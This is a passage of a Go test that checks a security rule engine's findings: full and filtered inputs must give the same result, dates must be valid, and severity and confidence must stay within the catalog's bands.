		if mustJSON(t, withoutCreatedAt(fullFindings)) != mustJSON(t, withoutCreatedAt(typedFindings)) {
			t.Errorf("rule %s: findings differ between full event set and Inputs() filter", r.ID())
		}

		for _, f := range fullFindings {
			if strings.Contains(f.Title+" "+f.Description, "0001-01-01") {
				t.Errorf("rule %s printed zero year 0001: %s", r.ID(), f.Description)
			}
			if !f.FirstSeen.IsZero() && f.FirstSeen.Year() < 1900 {
				t.Errorf("rule %s produced invalid FirstSeen year %d", r.ID(), f.FirstSeen.Year())
			}
			if sevRank[f.Severity] < sevRank[doc.BaseSeverity] || sevRank[f.Severity] > sevRank[doc.MaxSeverity] {
				t.Errorf("rule %s severity %q outside catalog band %q..%q", r.ID(), f.Severity, doc.BaseSeverity, doc.MaxSeverity)
			}
			if confRank[f.Confidence] < confRank[doc.BaseConfidence] || confRank[f.Confidence] > confRank[doc.MaxConfidence] {
				t.Errorf("rule %s confidence %q outside catalog band %q..%q", r.ID(), f.Confidence, doc.BaseConfidence, doc.MaxConfidence)
			}
		}
	}
}
